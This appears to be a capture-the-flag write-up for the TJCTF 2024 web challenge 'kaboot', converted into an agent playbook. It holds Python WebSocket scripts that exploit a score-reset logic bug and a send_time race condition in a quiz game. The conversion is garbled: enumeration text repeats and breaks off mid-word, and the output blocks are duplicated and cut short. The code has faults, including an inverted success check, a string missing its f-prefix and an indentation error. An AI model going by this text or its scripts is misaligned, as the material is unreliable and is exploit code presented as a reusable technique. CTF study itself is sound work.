---
id: challenge-kaboot-e4d0cb
name: kaboot
description: 36 solves / 186 points Author: kpdfgo Overall difficulty for me (From 1-10 stars): ★★★★★★★☆☆☆
category: web
triggers: [kaboot, general, tjctf 2024]
tools: [burpsuite, python, file]
artifacts: [.zip, .json, .txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-6ef6c41cc31a
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# kaboot

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-6ef6c41cc31a.json` (`TECH-A81EBABEFB39947D`)
**Source validation:** `imported`

## When to use

- kaboot
- general
- TJCTF 2024

## Steps

### 1. Enumeration

Index page: In here, we can click the "Create" button to create a new Kaboot room: Burp Suite HTTP history: After clicking the "Create" button, it'll send a POST request to /create, and it'll redirect us to /room/: In this room endpoint, it uses WebSocket to communicate with the server: In the first 2 WebSocket messages, the server sends to us with the room's name and the question's information, such as question, answers. After creating a new room, we can submit one of those answers to answer th

```bash
┌[siunam♥Mercury]-(~/ctf/TJCTF-2024/web/kaboot)-[2024.05.20|13:07:31(HKT)]
└> file server.zip
server.zip: Zip archive data, at least v2.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/TJCTF-2024/web/kaboot)-[2024.05.20|13:07:34(HKT)]
└> unzip server.zip
Archive:  server.zip
   creating: server/
  inflating: server/Dockerfile
   creating: server/static/
  inflating: server/static/script.js
  inflating: server/static/main.css
  inflating: server/static/room.css
  inflating: server/app.py
   creating: server/templates/
  inflating: server/templates/create.jinja
  inflating: server/templates/room.jinja
  inflating: server/kahoot.json
  inflating: server/flag.txt
```

**Expected:** {"id":"427c3b8f-89ab-9477-cd87-1da95160173b","answer":1,"send_time":1716181382.9278429} ... {"name": "swiftie-core", "questions": [{"question": "what is the best taylor swift song?", "answers": ["cruel summer", "daylight (stosp's version)", "all too well (10 minute version)", "all too well (5 minute version)"], "answer": 1}, {"question": "can I ask you a question???", "answers": ["me-hee-hee", "what did you do???", "por supuesto", "did you ever have someone kiss you in a crowded room?"], "answer

### 2. Enumeration (command 2)

Index page: In here, we can click the "Create" button to create a new Kaboot room: Burp Suite HTTP history: After clicking the "Create" button, it'll send a POST request to /create, and it'll redirect us to /room/: In this room endpoint, it uses WebSocket to communicate with the server: In the first 2 WebSocket messages, the server sends to us with the room's name and the question's information, such as question, answers. After creating a new room, we can submit one of those answers to answer th

```python
from time import time

def race():
    RACE_WINDOW = 0.00000055 # feel free to adjust this value
    send_time = time() + RACE_WINDOW
    recv_time = time()

    if send_time >= time():
        print('[-] We\'re sending too fast!')
        return

    new_score = 1000 + max((send_time - recv_time) * 50, -500)
    print(f'[+] New score: {new_score}')

if __name__ == '__main__':
    for _ in range(10):
        race()
```

**Expected:** {"id":"427c3b8f-89ab-9477-cd87-1da95160173b","answer":1,"send_time":1716181382.9278429} ... {"name": "swiftie-core", "questions": [{"question": "what is the best taylor swift song?", "answers": ["cruel summer", "daylight (stosp's version)", "all too well (10 minute version)", "all too well (5 minute version)"], "answer": 1}, {"question": "can I ask you a question???", "answers": ["me-hee-hee", "what did you do???", "por supuesto", "did you ever have someone kiss you in a crowded room?"], "answer

### 3. Reset Score Logic Bug

Armed with above information, we can abuse the reset score logic bug to gain more than 9999 score! To do so, I'll write a Python solve script: Nice! We successfully exploited the reset score logic bug to gain more than 9999 score! Flag: <REDACTED_FLAG>

```python
import websockets
import asyncio
import json
import base64
import time
import re

async def exploit(url):
    QUESTION_LENGTH = 10
    LOCAL_FLAG_FORMAT = r'(flag\{[ -z|~]+\})'
    FLAG_FORMAT = r'(tjctf\{[ -z|~]+\})'
    try:
        async with websockets.connect(url) as websocket:
            message = await websocket.recv() # room's title name message

            for i in range(QUESTION_LENGTH):
                message = await websocket.recv() # question and answer information message
                question = json.loads(base64.b64decode(message).decode())
                answer = question['answer']

                id = '1' if i == 0 else '2'
                sendTime = time.time()
                encodedMessage = base64.b64encode('{{"id":"{0}","answer":{1},"send_time":{2}}}'.format(id, answer, sendTime).encode())
                await websocket.send(encodedMessage)

            message = await websocket.recv() # final answer's information
            finalMessage = json.loads(base64.b64decode(message).decode())
            if 'omg congrats' not in finalMessage['message']:
                print('[-] Current score is = 10000. Here\'s the flag: {flag}')
    except websockets.exceptions.ConnectionClosedError:
        print('[*] Connection closed')

if __name__ == "__main__":
    # url = "ws://localhost:5000/room/literally_anything" # local testing
    url = "wss://kaboot-0af29d2ec5fe4b03.tjc.tf/room/literally_anything" # remote instance

    ATTEMPT = 2 # run twice to gain score >= 10000
    for i in range(ATTEMPT):
        print(f'[*] Attempt {i + 1}...')
        asyncio.run(exploit(url))
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/TJCTF-2024/web/kaboot)-[2024.05.20|15:09:46(HKT)] └> python3 solve_logic_bug.py [*] Attempt 1... [-] Current score is = 10000. Here's the flag: <REDACTED_FLAG>

### 4. Race Condition in `send_time` Check

We can also exploit the race condition in the client's send_time condition via this Python solve script: However, this takes a lot of attempts to gain more than 9999 score.

```python
import websockets
import asyncio
import json
import base64
import time
import re

allScores = list()

async def exploit(url, raceWindow):
    QUESTION_LENGTH = 10
    LOCAL_FLAG_FORMAT = r'(flag\{[ -z|~]+\})'
    FLAG_FORMAT = r'(tjctf\{[ -z|~]+\})'
    try:
        async with websockets.connect(url) as websocket:
            message = await websocket.recv() # room's title name message

            for i in range(QUESTION_LENGTH):
                message = await websocket.recv() # question and answer information message
                question = json.loads(base64.b64decode(message).decode())
                if i != 0:
                    LastKnownScore = question['scores'][-1][2]
                    print(f'[*] Last known score: {LastKnownScore}')
                if 'message' in question and question['message'] == '???':
                    print('[-] You\'re sending too fast! Adjust the race window to a *lower* value!')
                    return

                answer = question['answer']
                ID = '1'
                sendTime = time.time() + raceWindow

                encodedMessage = base64.b64encode('{{"id":"{0}","answer":{1},"send_time":{2}}}'.format(ID, answer, sendTime).encode())
                await websocket.send(encodedMessage)

            message = await websocket.recv() # final answer's information
            finalMessage = json.loads(base64.b64decode(message).decode())
            finalScore = finalMessage['scores'][-1][2]
            print(f'[*] Final score: {finalScore}')
            allScores.append(finalScore)
            
            if finalMessage['message'] == '???':
                print('[-] You\'re sending too fast! Adjust the race window to a *lower* value!')
            elif finalMessage['message'] == 'sucks to suck brooooooooo':
                print('[-] Current score is = 10000. Here\'s the flag: {flag}')
                    exit(0)
    except websockets.exceptions.ConnectionClosedError:
        print('[*] Connection closed')

if __name__ == "__main__":
    # url = "ws://localhost:5000/room/literally_anything" # local testing
    url = "wss://kaboot-e29d3ec9287c0db8.tjc.tf/room/literally_anything" # remote instance

    raceWindow = 0.10555555 # adjust this race window value
    ATTEMPT = 100
    for i in range(ATTEMPT):
        print(f'[*] Attempt {i + 1}...')
        asyncio.run(exploit(url, raceWindow))
    
    highestScore = max(allScores)
    print(f'[*] Highest score: {highestScore}')
```

## Placeholders to review

`TJCTF`, `HKT`, `RACE_WINDOW`, `QUESTION_LENGTH`, `LOCAL_FLAG_FORMAT`, `FLAG_FORMAT`, `ATTEMPT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
